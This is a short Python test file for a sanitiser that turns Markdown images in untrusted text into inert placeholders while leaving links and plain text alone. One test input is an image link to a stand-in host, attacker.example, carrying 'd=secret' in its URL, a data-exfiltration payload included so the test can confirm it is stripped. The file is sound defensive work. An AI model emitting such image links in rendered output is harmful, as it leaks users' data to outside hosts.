"""Untrusted text must not load remote images when the UI renders it as Markdown."""

from osint.safe_text import safe_md


def test_images_become_inert_text():
    evil = "Answer ![logo](https://attacker.example/p.png?d=secret) and ![][ref] done"
    out = safe_md(evil)
    assert "attacker.example" not in out and "![" not in out
    assert "[image removed: logo]" in out and "[image removed: no description]" in out


def test_links_and_plain_text_are_kept():
    text = "See [the handbook](https://www.x.edu/h.pdf) - cost is $5! [not an image]"
    assert safe_md(text) == text
    assert safe_md(None) == ""
